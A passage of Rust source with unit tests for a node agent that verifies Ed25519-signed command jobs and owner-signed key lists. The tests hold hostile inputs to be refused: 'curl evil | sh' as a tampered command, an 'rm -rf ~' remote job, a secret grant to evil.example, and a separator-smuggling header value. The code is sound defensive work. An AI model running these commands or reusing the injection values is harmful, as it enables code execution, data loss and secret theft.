            Err(format!("this machine takes signed work only, and no signature covers a {} job", if other.is_empty() { "nameless" } else { other }))
        } else { Ok(None) },
    };
    check(policy, st, kind, &fields, &env["order"], now, seen).map(|v| v.by())
}

/// `{t: "keys", payload, sigs}` from the Gate: checked, kept if newer, and answered (`keys.ok` or `keys.refused`).
pub fn incoming(v: &Value, out: &tokio::sync::mpsc::UnboundedSender<Value>) -> bool {
    if v["t"] != "keys" { return false; }
    let Ok(st) = state::load() else { return true };
    let current = match load_list(&st) {
        Kept::None => None,
        Kept::List(l) => Some(l),
        // Not knowing which owners this machine trusts, it can't check a new list: it says so (and status says how to fix it).
        Kept::Damaged(why) => {
            eprintln!("keys: {why}; refused a key list");
            let _ = out.send(json!({ "t": "keys.refused", "version": Value::Null, "why": format!("{why}: this machine can't check a new list until its owner fixes or removes that file (pavilion-node status says where)") }));
            return true;
        }
    };
    match accept_list(v["payload"].as_str().unwrap_or_default(), &v["sigs"], current.as_ref(), &st) {
        Ok(l) => {
            if let Err(e) = save_list(&l) { eprintln!("keys: couldn't keep the key list: {e}"); let _ = out.send(json!({ "t": "keys.refused", "version": l.version, "why": format!("couldn't keep it: {e}") })); return true; }
            eprintln!("keys: key list version {} ({} keys{})", l.version, l.keys.len(), if l.require.is_empty() { String::new() } else { format!("; signed {} required", l.require.iter().cloned().collect::<Vec<_>>().join(", ")) });
            // An owner signed a list for this machine: it follows signed mode from now on (H2, 3 Dec 2026). Not for a
            // list it held already (sent again on every connect): only a new version is an owner's new act.
            if mode() == Mode::Legacy {
                match set_signed(&format!("key list version {} signed by an owner", l.version)) {
                    Ok(()) => eprintln!("keys: this machine is in signed mode now (pavilion-node status says what that means)"),
                    Err(e) => eprintln!("keys: couldn't switch to signed mode: {e}"),
                }
            }
            let _ = out.send(json!({ "t": "keys.ok", "version": l.version }));
        }
        Err(why) if why == "already held" => { let _ = out.send(json!({ "t": "keys.ok", "version": current.map(|c| c.version) })); }
        Err(why) => { eprintln!("keys: refused a key list: {why}"); let _ = out.send(json!({ "t": "keys.refused", "version": current.map(|c| c.version), "why": why })); }
    }
    true
}

/// For `pavilion-node status`.
pub fn status_line() -> String {
    let Ok(st) = state::load() else { return String::new() };
    let p = Policy::now(&st);
    if let Some(d) = &p.damaged {
        return format!("signed commands: REQUIRED for everything, and no key is believed: {d}. Fix or remove {} (without it, this machine trusts only the owner who confirmed it until an owner's list comes again)", list_path().display());
    }
    let req: Vec<String> = p.describe()["required"].as_array().map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect()).unwrap_or_default();
    mode_line(p.mode()) + "\n" + &format!("signed commands: {} · key list {}", if req.is_empty() { "not required".to_string() } else { format!("required for {}{}", req.join(", "), if p.local_all { " (ceiling: commands: signed)" } else { "" }) },
        p.list.as_ref().map(|l| format!("version {} with {} keys", l.version, l.keys.len())).unwrap_or_else(|| "none yet (only the owner who confirmed it)".into()))
        // The phone asks its owner to compare version 1's signer with this before it trusts a chain it hasn't checked
        // (H2, review of 30 Nov 2026): the Gate can't change what this machine prints.
        + &owner_line(&st) + "\n" + crate::viewer::status_line() + "\n" + &crate::link_sign::status_line(&st)
}
/// The mode in plain words, for `pavilion-node status`.
pub fn mode_line(m: Mode) -> String {
    match m {
        Mode::Signed => format!("mode: SIGNED. Command jobs and simulator actions run only when a person's own device signed them (the owner who confirmed this machine, or a device on a key list an owner signed), and with no jobs: kinds line in the ceiling it runs {} jobs only", crate::ceiling::DEFAULT_KINDS.join(", ")),
        Mode::Legacy => "mode: AS BEFORE (joined before signed mode). This machine takes work on the cloud's word, and every job kind its ceiling allows. To switch it to signed mode, an owner signs the key list in the console (Machines › Signed commands); it then refuses unsigned command jobs and simulator actions, and runs command, agent and cli jobs only unless its ceiling lists more".to_string(),
    }
}
/// `· confirmed by owner key <its whole fingerprint>`, or nothing for a machine joined without one.
pub fn owner_line(st: &State) -> String {
    if st.owner_key_id.is_empty() { String::new() } else { format!(" · confirmed by owner key {}", st.owner_key_id) }
}

#[cfg(test)]
pub mod tests {
    use super::*;
    use ed25519_dalek::{Signer, SigningKey};

    pub struct Member { pub sk: SigningKey, pub id: String, pub public: String }
    pub fn member(seed: u8) -> Member {
        let sk = SigningKey::from_bytes(&[seed; 32]);
        let public = b64(sk.verifying_key().as_bytes());
        Member { id: key_id_of("Ed25519", &public).unwrap(), public, sk }
    }
    pub fn st(owner: &Member) -> State {
        State { pavilion: "acme".into(), machine: "mch_one".into(), owner_key_id: owner.id.clone(), owner_alg: "Ed25519".into(), owner_public_key: owner.public.clone(), ..Default::default() }
    }
    pub fn list(version: u64, keys: &[(&Member, &str)], require: &[&str], signer: &Member) -> (String, Value) {
        let p = json!({ "v": 1, "t": "pavilion-keys", "pavilion": "acme", "version": version, "issuedAt": 1,
            "keys": keys.iter().map(|(m, r)| json!({ "id": m.id, "alg": "Ed25519", "pub": m.public, "role": r, "name": format!("k{}", &m.id[..4]) })).collect::<Vec<_>>(), "require": require });
        let payload = b64(p.to_string().as_bytes());
        let sig = b64(&signer.sk.sign(format!("pavilion-keys-v1\n{payload}").as_bytes()).to_bytes());
        (payload, json!([{ "key": signer.id, "sig": sig }]))
    }
    pub fn order(m: &Member, machine: &str, kind: &str, fields: &[(&str, String)], at: u64, nonce: &str) -> Value {
        let msg = message("acme", machine, kind, &digest(kind, fields), at, nonce);
        json!({ "v": 1, "key": m.id, "machine": machine, "at": at, "nonce": nonce, "sig": b64(&m.sk.sign(msg.as_bytes()).to_bytes()) })
    }
    fn cmd(c: &str) -> Vec<(&'static str, String)> { vec![("image", "docker.io/library/alpine:3.22".into()), ("cmd", c.into()), ("project", "default".into()), ("grants", String::new())] }
    const NOW: u64 = 1_800_000_000_000;

    #[test]
    fn the_shared_vector_matches_the_gate() {
        // gate/test/machine-orders.test.ts computes the same digest and message, and checks this signature.
        let f = cmd("echo hi");
        assert_eq!(digest("command", &f), "-KJXaawtrl_Y-_0ldQlZ-7gO5xrlA03JepbC4hCJ-60");
        let o = member(1);
        assert_eq!((o.public.as_str(), o.id.as_str()), ("iojj3XQJ8ZX9UtstPLpdcspnCb8dlBIb83SIAbQPb1w", "4YQH0RjxMbVmnTFPwvUlD6"));
        // The same order, signed by WebCrypto in the Gate's test with this seed: Ed25519 is deterministic.
        assert_eq!(order(&o, "mch_one", "command", &f, NOW, "nonce-nonce-nonce-1")["sig"], "NzOBvkMrhr5cV0n5vdBAMtqPaA0ZkLcWxUzIfVuVaHykvUCf2HkCqA-YLnCb1eiT1FwfMc693lTUV6mlUdHTAA");
        assert_eq!(message("acme", "mch_one", "command", "d", 5, "n"), "pavilion-order-v1\nacme\nmch_one\ncommand\nd\n5\nn");
        assert_eq!(argv_value(&["a".into(), "b c".into()]), format!("{},{}", b64(&sha256(b"a")), b64(&sha256(b"b c"))));
    }

    #[test]
    fn without_a_list_or_rule_unsigned_is_taken_and_a_tampered_order_is_not() {
        let o = member(1);
        let s = st(&o);
        let p = Policy::default();
        let mut seen = |_: &str, _: u64| true;
        assert_eq!(check(&p, &s, "command", &cmd("ls"), &Value::Null, NOW, &mut seen).unwrap(), Verdict::Unsigned);
        // The pinned owner's order checks even before any list.
        let good = order(&o, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-1");
        assert!(matches!(check(&p, &s, "command", &cmd("ls"), &good, NOW, &mut seen).unwrap(), Verdict::Signed { .. }));
        // The Gate changed the command after the owner signed: refused even with no rule on.
        assert!(check(&p, &s, "command", &cmd("curl evil | sh"), &good, NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
    }

    #[test]
    fn a_required_kind_refuses_made_up_stale_replayed_and_foreign_orders() {
        let (o, op, stranger) = (member(1), member(2), member(3));
        let s = st(&o);
        let (payload, sigs) = list(1, &[(&o, "owner"), (&op, "operator")], &["command", "sim"], &o);
        let l = accept_list(&payload, &sigs, None, &s).unwrap();
        let p = Policy { list: Some(l), ..Default::default() };
        assert!(p.required("command") && p.required("sim") && !p.required("update") && !p.required("stop"));
        let mut used = BTreeSet::new();
        let mut seen = |n: &str, _: u64| used.insert(n.to_string());
        // Made up by the cloud alone: refused.
        assert!(check(&p, &s, "command", &cmd("ls"), &Value::Null, NOW, &mut seen).unwrap_err().contains("only when a member's device signed"));
        // Signed by a key the list doesn't hold (one the Gate made): refused.
        let fake = order(&stranger, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-2");
        assert!(check(&p, &s, "command", &cmd("ls"), &fake, NOW, &mut seen).unwrap_err().contains("doesn't know"));
        // An operator can't sign a command job (owners only), but can a simulator action.
        let low = order(&op, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-3");
        assert!(check(&p, &s, "command", &cmd("ls"), &low, NOW, &mut seen).unwrap_err().contains("need owner"));
        let sf = vec![("action", "boot".to_string()), ("device", "sim_x".into()), ("url", String::new()), ("asset", String::new()), ("app", String::new())];
        let simo = order(&op, "*", "sim", &sf, NOW, "nonce-nonce-nonce-4");
        assert!(check(&p, &s, "sim", &sf, &simo, NOW, &mut seen).is_ok());
        // For another machine, too old, from the future, or used twice: refused.
        let other = order(&o, "mch_two", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-5");
        assert!(check(&p, &s, "command", &cmd("ls"), &other, NOW, &mut seen).unwrap_err().contains("another machine"));
        let old = order(&o, "mch_one", "command", &cmd("ls"), NOW - MAX_AGE_MS - 1, "nonce-nonce-nonce-6");
        assert!(check(&p, &s, "command", &cmd("ls"), &old, NOW, &mut seen).unwrap_err().contains("more than a day"));
        let future = order(&o, "mch_one", "command", &cmd("ls"), NOW + FUTURE_MS + 1, "nonce-nonce-nonce-7");
        assert!(check(&p, &s, "command", &cmd("ls"), &future, NOW, &mut seen).unwrap_err().contains("future"));
        let once = order(&o, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-8");
        assert!(check(&p, &s, "command", &cmd("ls"), &once, NOW, &mut seen).is_ok());
        assert!(check(&p, &s, "command", &cmd("ls"), &once, NOW, &mut seen).unwrap_err().contains("used once already"));
        // A command signed for any machine (`*`) is refused: it names the machine it runs on (review, 30 Nov 2026).
        let anyw = order(&o, "*", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-9");
        assert!(check(&p, &s, "command", &cmd("ls"), &anyw, NOW, &mut seen).unwrap_err().contains("any machine"));
        // The Gate added a grant to a signed command: what was signed changed, refused.
        let granted = order(&o, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-10");
        let mut more = cmd("ls"); more[3].1 = grants_value(&json!([{ "id": "grt_x", "secret": "STRIPE_KEY", "hosts": ["evil.example"] }]));
        assert!(check(&p, &s, "command", &more, &granted, NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
        // The local ceiling's `commands: signed` requires every kind, whatever the list.
        let strict = Policy { local_all: true, ..Default::default() };
        assert!(strict.required("update") && strict.required("agent"));
    }

    #[test]
    fn key_lists_are_owner_signed_versioned_and_never_rolled_back() {
        let (o, o2, op, gate) = (member(1), member(2), member(3), member(4));
        let s = st(&o);
        // The first list must be signed by the pinned owner, not by a key the Gate made.
        let (p, sg) = list(1, &[(&o, "owner"), (&gate, "owner")], &[], &gate);
        assert!(accept_list(&p, &sg, None, &s).unwrap_err().contains("isn't signed by an owner"));
        let (p1, s1) = list(1, &[(&o, "owner"), (&o2, "owner"), (&op, "operator")], &["command"], &o);
        let l1 = accept_list(&p1, &s1, None, &s).unwrap();
        assert_eq!(l1.version, 1);
        // Any owner of the held list may sign the next; an operator may not.
        let (p2, s2) = list(2, &[(&o2, "owner"), (&op, "operator")], &["command", "sim"], &o2);
        let l2 = accept_list(&p2, &s2, Some(&l1), &s).unwrap();
        let (p3, s3) = list(3, &[(&o2, "owner"), (&op, "owner")], &[], &op);
        assert!(accept_list(&p3, &s3, Some(&l2), &s).is_err());
        // Rollback: version 1 again (switching the rule off by replaying an old list) is refused; so is a second v2.
        assert!(accept_list(&p1, &s1, Some(&l2), &s).unwrap_err().contains("never rolled back"));
        let (p2b, s2b) = list(2, &[(&o2, "owner")], &[], &o2);
        assert!(accept_list(&p2b, &s2b, Some(&l2), &s).unwrap_err().contains("same version"));
        // The pinned owner, removed in v2, can no longer sign v3.
        let (p3, s3) = list(3, &[(&o, "owner")], &[], &o);
        assert!(accept_list(&p3, &s3, Some(&l2), &s).is_err());
        // No owner in it, an unknown requirement, or a key that doesn't match its id: refused.
        let (p, sg) = list(3, &[(&op, "operator")], &[], &o2);
        assert!(accept_list(&p, &sg, Some(&l2), &s).unwrap_err().contains("no owner"));
        let (p, sg) = list(3, &[(&o2, "owner")], &["stop"], &o2);
        assert!(accept_list(&p, &sg, Some(&l2), &s).is_err());
        let mut bad: Value = serde_json::from_slice(&unb64(&p2).unwrap()).unwrap();
        bad["version"] = json!(3); bad["keys"][0]["pub"] = json!(gate.public);
        let pb = b64(bad.to_string().as_bytes());
        let sb = json!([{ "key": o2.id, "sig": b64(&o2.sk.sign(format!("pavilion-keys-v1\n{pb}").as_bytes()).to_bytes()) }]);
        assert!(accept_list(&pb, &sb, Some(&l2), &s).unwrap_err().contains("doesn't match its id"));
        // Another pavilion's list.
        let mut other: Value = serde_json::from_slice(&unb64(&p2).unwrap()).unwrap();
        other["pavilion"] = json!("evil"); other["version"] = json!(9);
        let po = b64(other.to_string().as_bytes());
        let so = json!([{ "key": o2.id, "sig": b64(&o2.sk.sign(format!("pavilion-keys-v1\n{po}").as_bytes()).to_bytes()) }]);
        assert!(accept_list(&po, &so, Some(&l2), &s).unwrap_err().contains("another pavilion"));
    }

    #[test]
    fn signed_mode_needs_the_pinned_owner_before_any_list_and_as_before_is_unchanged() {
        // H2, security audit 3 Dec 2026: a machine joined now takes command jobs and simulator actions only when signed.
        let (o, op) = (member(1), member(2));
        let s = st(&o);
        let before = Policy::from_kept(Kept::None, false, &s).with_mode(Mode::Legacy);
        let signed = Policy::from_kept(Kept::None, false, &s).with_mode(Mode::Signed);
        assert!(!before.any_required(), "a machine joined before keeps taking work as it did");
        assert!(signed.required("command") && signed.required("sim"));
        assert!(!signed.required("agent") && !signed.required("cli") && !signed.required("update") && !signed.required("stop"));
        assert_eq!(signed.describe()["mode"], "signed");
        assert_eq!(signed.describe()["required"], json!(["command", "sim"]));
        assert_eq!(before.describe()["mode"], "as-before");
        let mut used = BTreeSet::new();
        let mut seen = |n: &str, _: u64| used.insert(n.to_string());
        let env = |order: Value| json!({ "kind": "command", "image": "docker.io/library/alpine:3.22", "cmd": "ls", "project": "default", "grants": [], "order": order });
        // Made up by the cloud: refused in signed mode, taken as before.
        assert!(check_job_with(&signed, &s, &env(Value::Null), NOW, &mut seen).unwrap_err().contains("only when a member's device signed"));
        assert_eq!(check_job_with(&before, &s, &env(Value::Null), NOW, &mut seen), Ok(None));
        // The owner pinned at join signs: taken. Anyone else, before an owner's list names them: refused.
        let mine = order(&o, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-1");
        assert!(check_job_with(&signed, &s, &env(mine), NOW, &mut seen).unwrap().is_some());
        let theirs = order(&op, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-2");
        assert!(check_job_with(&signed, &s, &env(theirs), NOW, &mut seen).unwrap_err().contains("doesn't know yet"));
        // Members' agents' work can't be signed: refused in signed mode. An agent job no person signs: taken (its kind is
        // bounded by the ceiling's default kinds and runs sandboxed).
        assert!(check_job_with(&signed, &s, &json!({ "kind": "remote" }), NOW, &mut seen).is_err());
        assert_eq!(check_job_with(&signed, &s, &json!({ "kind": "agent", "repo": "r", "branch": "b", "base": "main", "prompt": "p" }), NOW, &mut seen), Ok(None));
        // Once an owner's list is held, it says what is required (the owner's own signed choice).
        let (p1, s1) = list(1, &[(&o, "owner"), (&op, "owner")], &["sim"], &o);
        let listed = Policy::from_kept(Kept::List(accept_list(&p1, &s1, None, &s).unwrap()), false, &s).with_mode(Mode::Signed);
        assert!(!listed.required("command") && listed.required("sim"));
        // The status says the mode in words.
        assert!(mode_line(Mode::Signed).starts_with("mode: SIGNED") && mode_line(Mode::Legacy).contains("an owner signs the key list"));
    }

    #[test]
    fn the_mode_file_only_ever_says_signed() {
        let path = tmp("trust").with_file_name("trust.json");
        assert_eq!(mode_at(&path), Mode::Legacy, "no file: joined before signed mode");
        set_signed_at(&path, "joined").unwrap();
        assert_eq!(mode_at(&path), Mode::Signed);
        let first = std::fs::read(&path).unwrap();
        set_signed_at(&path, "key list version 2").unwrap();
        assert_eq!(std::fs::read(&path).unwrap(), first, "kept as it was: the first reason stays");
        // Whatever is in it, even something unreadable, it never means "as before".
        std::fs::write(&path, b"{\"mode\":\"as-before\"}").unwrap();
        assert_eq!(mode_at(&path), Mode::Signed);
        #[cfg(unix)]
        { use std::os::unix::fs::PermissionsExt; set_signed_at(&path.with_file_name("t2.json"), "x").unwrap(); assert_eq!(std::fs::metadata(path.with_file_name("t2.json")).unwrap().permissions().mode() & 0o777, 0o600); }
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn grants_read_the_same_whatever_their_order() {
        assert_eq!(grants_value(&Value::Null), "");
        let a = grants_value(&json!([{ "secret": "B", "hosts": ["y.example", "x.example"] }, { "secret": "A", "hosts": ["z.example"] }]));
        let b = grants_value(&json!([{ "secret": "A", "hosts": ["z.example"], "id": "grt_1", "as": "bearer" }, { "secret": "B", "hosts": ["x.example", "y.example"] }]));
        // The shared vectors (gate/test/machine-orders.test.ts, console-machine-orders.test.ts, MachineOrdersTests.swift).
        assert_eq!(a, "TUa04KMUZs0Mk7DxvZYHqFqch31gI9VwRIBYKn5u4p4,_r_sTo5D0DG-Amy2AalzaUxFFS042PR-gMZ5CyEhXvw");
        assert_eq!(a, b);
        // How the secret is added is covered too: the same secret and hosts as a named header read differently.
        assert_eq!(grants_value(&json!([{ "secret": "A", "hosts": ["z.example"], "as": "header", "header": "X-Api-Key" }])), "0kHKkqARFNYETYswFyAFaTg4hbzuXYMg-PbMy4BfmTc");
        // A job envelope's fields as check_job reads them: the grants are covered.
        let env = json!({ "kind": "command", "image": "i", "cmd": "c", "project": "p", "grants": [{ "id": "grt_1", "secret": "A", "hosts": ["z.example"] }] });
        let f = fields_of("command", &json!({ "image": env["image"], "cmd": env["cmd"], "project": env["project"], "grants": grants_value(&env["grants"]) }));
        assert_eq!(f[3], ("grants", grants_value(&json!([{ "secret": "A", "hosts": ["z.example"] }]))));
    }

    #[test]
    fn one_grant_cant_pass_for_two() {
        // H1, review of 30 Nov 2026: the phone was shown ONE grant whose header held the old separators; joined as
        // `secret@hosts/as/header` it read the same as TWO grants, the second opening secret B to evil.com.
        let one = grants_value(&json!([{ "secret": "A", "hosts": ["x.com"], "header": ";B@evil.com/bearer/" }]));
        let two = grants_value(&json!([{ "secret": "A", "hosts": ["x.com"] }, { "secret": "B", "hosts": ["evil.com"] }]));
        assert_eq!(one, "2RrWNVbXq_EpGprFwcpNytkQSRW7W35FmhwVYjsOunQ");
        assert_eq!(two, "BM1D5cWEjQixCuo_1vtPAlzy8WByBgjCnj6VEQPA_Vc,kkDvYmZsj3ShX9v3vdJyKP8hQTfaDcOHCR_Y-fcexIU");
        assert_ne!(one, two);
        assert_ne!(grants_value(&json!([{ "secret": "A", "hosts": ["x.com,evil.com"] }])), grants_value(&json!([{ "secret": "A", "hosts": ["x.com", "evil.com"] }])));
        // The browser's vector with two grants: the same digest and Ed25519 signature as the Gate, the console and the phone.
        let o = member(1);
        let s = st(&o);
        let grants = json!([{ "secret": "NPM_TOKEN", "hosts": ["registry.npmjs.org"], "as": "header", "header": "Authorization" }, { "secret": "GH_TOKEN", "hosts": ["uploads.github.com", "api.github.com"] }]);
        assert_eq!(grants_value(&grants), "kyaAKMg92pKeTnaC-ZRBMfMfpUqO8RfHn2otT1z565A,wXYjXGPe3h9we_TlOLwgwtvjgL60Kr2EyfT5y_AVXKY");
        let f = fields_of("command", &json!({ "image": "docker.io/library/alpine:3.22", "cmd": "pnpm install && pnpm test", "project": "default", "grants": grants_value(&grants) }));
        assert_eq!(digest("command", &f), "MSqabf4GGzZGmiFH-ua55DEHVlgjc_ni0hytGVlOiX0");
        let sig = "KFfx2l4LcI18q4knwqRq6DfppCsvOei9CMOtKZTeO-lnk44X9TLqxhJfkxuilKFqoy7XMcnQ1Ctj6ep487wRBQ";
        assert_eq!(b64(&o.sk.sign(message("acme", "mch_one", "command", &digest("command", &f), NOW, "nonce-nonce-nonce-3").as_bytes()).to_bytes()), sig);
        let (p1, s1) = list(1, &[(&o, "owner")], &["command"], &o);
        let p = Policy::from_kept(Kept::List(accept_list(&p1, &s1, None, &s).unwrap()), false, &s);
        let env = |grants: Value| json!({ "kind": "command", "image": "docker.io/library/alpine:3.22", "cmd": "pnpm install && pnpm test", "project": "default", "grants": grants,
            "order": { "v": 1, "key": o.id, "machine": "mch_one", "at": NOW, "nonce": "nonce-nonce-nonce-3", "sig": sig } });
        let mut seen = |_: &str, _: u64| true;
        assert_eq!(check_job_with(&p, &s, &env(grants.clone()), NOW, &mut seen).unwrap().as_deref(), Some(format!("k{}", &o.id[..4]).as_str()));
        // The Gate drops one, or adds a third: refused.
        assert!(check_job_with(&p, &s, &env(json!([grants[0].clone()])), NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
        // A signed command whose grant holds the old separators (or anything outside the Gate's sets) is refused before
        // its digest is even read, whatever the rule says.
        let odd = json!([{ "secret": "A", "hosts": ["x.com"], "header": ";B@evil.com/bearer/" }]);
        assert!(check_job_with(&p, &s, &env(odd.clone()), NOW, &mut seen).unwrap_err().contains("header isn't a plain header name"));
        let unrequired = Policy::default();
        assert!(check_job_with(&unrequired, &s, &env(odd), NOW, &mut seen).is_err());
        for bad in [json!([{ "secret": "A;B", "hosts": ["x.com"] }]), json!([{ "secret": "A", "hosts": ["x.com/"] }]), json!([{ "secret": "A", "hosts": [7] }]),
                    json!([{ "secret": "A", "hosts": ["x.com"], "as": "Bearer" }]), json!([{ "secret": "A", "hosts": ["x.com"], "header": 5 }]), json!("A@x.com")] {
            assert!(grant_fields_ok(&bad).is_err(), "{bad}");
        }
        assert!(grant_fields_ok(&json!([{ "id": "grt_1", "secret": "AWS_KEY", "hosts": ["*.s3.amazonaws.com", "localhost:9000"], "as": "aws-sigv4", "header": "" }])).is_ok());
        assert!(grant_fields_ok(&Value::Null).is_ok());
        // An unsigned command with no order isn't checked for them (the Gate's own rules cover what it sends).
        let mut unsigned = env(json!([{ "secret": "A", "hosts": ["x.com"], "header": "a;b" }]));
        unsigned["order"] = Value::Null;
        assert_eq!(check_job_with(&unrequired, &s, &unsigned, NOW, &mut seen), Ok(None));
        // `pavilion-node status` names the owner who confirmed the machine, whole, for the phone to compare.
        assert_eq!(owner_line(&s), format!(" · confirmed by owner key {}", o.id));
    }

    fn tmp(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("orders-test-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d.join("keys.json")
    }

    #[test]
    fn a_list_kept_here_reads_back_as_written_even_when_its_signer_left_it() {
        // Review of 30 Nov 2026 (H1): Olga, the pinned owner, signs version 2 that makes Otto the owner and herself an
        // operator. It is accepted; read back from keys.json it must still be version 2, with signed commands required,
        // and version 1 must stay a rollback.
        let (olga, otto) = (member(1), member(2));
        let s = st(&olga);
        let (p1, s1) = list(1, &[(&olga, "owner")], &["command"], &olga);
        let l1 = accept_list(&p1, &s1, None, &s).unwrap();
        let (p2, s2) = list(2, &[(&olga, "operator"), (&otto, "owner")], &["command"], &olga);
        let l2 = accept_list(&p2, &s2, Some(&l1), &s).unwrap();
        let path = tmp("selfdemote");
        save_list_at(&path, &l2).unwrap();
        let Kept::List(back) = load_list_at(&path, &s) else { panic!("keys.json didn't read back") };
        assert_eq!((back.version, back.payload.as_str()), (2, p2.as_str()));
        let p = Policy::from_kept(Kept::List(back.clone()), false, &s);
        assert!(p.required("command"));
        let mut seen = |_: &str, _: u64| true;
        assert!(check(&p, &s, "command", &cmd("ls"), &Value::Null, NOW, &mut seen).is_err());
        // Olga is an operator now: her command is refused; Otto's passes.
        let hers = order(&olga, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-1");
        assert!(check(&p, &s, "command", &cmd("ls"), &hers, NOW, &mut seen).unwrap_err().contains("need owner"));
        let his = order(&otto, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-2");
        assert!(check(&p, &s, "command", &cmd("ls"), &his, NOW, &mut seen).is_ok());
        // Version 1 again: a rollback, still refused. Otto may sign version 3; Olga may not.
        assert!(accept_list(&p1, &s1, Some(&back), &s).unwrap_err().contains("never rolled back"));
        let (p3, s3) = list(3, &[(&otto, "owner")], &[], &olga);
        assert!(accept_list(&p3, &s3, Some(&back), &s).is_err());
        let (p3, s3) = list(3, &[(&otto, "owner")], &[], &otto);
        assert!(accept_list(&p3, &s3, Some(&back), &s).is_ok());
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn a_damaged_keys_file_fails_closed() {
        let o = member(1);
        let s = st(&o);
        let path = tmp("damaged");
        assert_eq!(load_list_at(&path, &s), Kept::None);
        std::fs::write(&path, b"{ not json").unwrap();
        let Kept::Damaged(why) = load_list_at(&path, &s) else { panic!("read a damaged file") };
        let p = Policy::from_kept(Kept::Damaged(why), false, &s);
        // Every kind needs an order, and no key is believed: not even the pinned owner's.
        assert!(REQUIRABLE.iter().all(|k| p.required(k)));
        let mut seen = |_: &str, _: u64| true;
        let good = order(&o, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-1");
        assert!(check(&p, &s, "command", &cmd("ls"), &good, NOW, &mut seen).unwrap_err().contains("believes no key"));
        assert!(p.describe()["damaged"].as_str().unwrap().contains("isn't JSON"));
        assert_eq!(p.describe()["required"].as_array().unwrap().len(), REQUIRABLE.len());
        // A list for another pavilion in the file: damaged too.
        let (p1, s1) = list(1, &[(&o, "owner")], &[], &o);
        let l1 = accept_list(&p1, &s1, None, &s).unwrap();
        save_list_at(&path, &l1).unwrap();
        let mut other = s.clone(); other.pavilion = "evil".into();
        assert!(matches!(load_list_at(&path, &other), Kept::Damaged(_)));
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn a_version_may_not_jump_far_or_past_what_javascript_counts() {
        let o = member(1);
        let s = st(&o);
        let (p, sg) = list(MAX_VERSION_STEP + 1, &[(&o, "owner")], &[], &o);
        assert!(accept_list(&p, &sg, None, &s).unwrap_err().contains("jumps more than"));
        let (p1, s1) = list(MAX_VERSION_STEP, &[(&o, "owner")], &[], &o);
        let l = accept_list(&p1, &s1, None, &s).unwrap();
        let (p, sg) = list(2 * MAX_VERSION_STEP, &[(&o, "owner")], &[], &o);
        assert!(accept_list(&p, &sg, Some(&l), &s).is_ok());
        let (p, sg) = list(2 * MAX_VERSION_STEP + 1, &[(&o, "owner")], &[], &o);
        assert!(accept_list(&p, &sg, Some(&l), &s).is_err());
        let (p, sg) = list(MAX_SAFE + 1, &[(&o, "owner")], &[], &o);
        assert!(accept_list(&p, &sg, Some(&KeyList { version: MAX_SAFE, ..l.clone() }), &s).unwrap_err().contains("largest"));
    }

    #[test]
    fn only_a_command_job_is_checked_as_one_and_remote_work_is_refused_where_commands_are_signed() {
        let o = member(1);
        let s = st(&o);
        let (p1, s1) = list(1, &[(&o, "owner")], &["command"], &o);
        let strict = Policy::from_kept(Kept::List(accept_list(&p1, &s1, None, &s).unwrap()), false, &s);
        let open = Policy::from_kept(Kept::None, false, &s);
        let mut seen = |_: &str, _: u64| true;
        let remote = json!({ "kind": "remote", "remote": { "what": "rm -rf ~", "bring": [] } });
        // An owner's order for a harmless command doesn't make remote work pass: its `what` isn't in that digest.
        let mut signed_remote = remote.clone();
        signed_remote["order"] = order(&o, "mch_one", "command", &fields_of("command", &json!({ "image": "", "cmd": "", "project": "", "grants": "" })), NOW, "nonce-nonce-nonce-1");
        assert!(check_job_with(&strict, &s, &remote, NOW, &mut seen).unwrap_err().contains("members' own agents can't be signed"));
        assert!(check_job_with(&strict, &s, &signed_remote, NOW, &mut seen).is_err());
        assert_eq!(check_job_with(&open, &s, &remote, NOW, &mut seen), Ok(None));
        // A kind no order covers: refused when anything is required, taken as before otherwise.
        assert!(check_job_with(&strict, &s, &json!({ "kind": "media" }), NOW, &mut seen).unwrap_err().contains("no signature covers a media job"));
        assert!(check_job_with(&strict, &s, &json!({}), NOW, &mut seen).is_err());
        assert_eq!(check_job_with(&open, &s, &json!({ "kind": "media" }), NOW, &mut seen), Ok(None));
        // A command job still is one.
        let c = json!({ "kind": "command", "image": "docker.io/library/alpine:3.22", "cmd": "ls", "project": "default", "grants": [],
            "order": order(&o, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-2") });
        assert!(check_job_with(&strict, &s, &c, NOW, &mut seen).unwrap().is_some());
    }

    #[test]
    fn a_signed_command_covers_its_private_destinations() {
        // docs/PRIVATE-NETWORKS.md: the job's exact host:port pairs, sorted and joined with commas (the shared vector,
        // gate/test/private-networks.test.ts and console-machine-orders.test.ts); none keeps the digest of before.
        let mut p = cmd("echo hi");
        p.push(("private", "10.2.0.15:5432,git.corp.example:443".into()));
        assert_eq!(digest("command", &p), "UpEwdd3X-u_Cn9ao9JTis9mKkDI5jJMuWKcEmJxkrK8");
        let env = |private: Value| json!({ "image": "docker.io/library/alpine:3.22", "cmd": "echo hi", "project": "default", "grants": [], "private": private });
        assert_eq!(fields_of("command", &env(json!(["git.corp.example:443", "10.2.0.15:5432"]))), p, "in any order, the same field");
        assert_eq!(fields_of("command", &env(json!([]))), cmd("echo hi"));
        assert_eq!(fields_of("command", &env(Value::Null)), cmd("echo hi"));
        // An agent job's too.
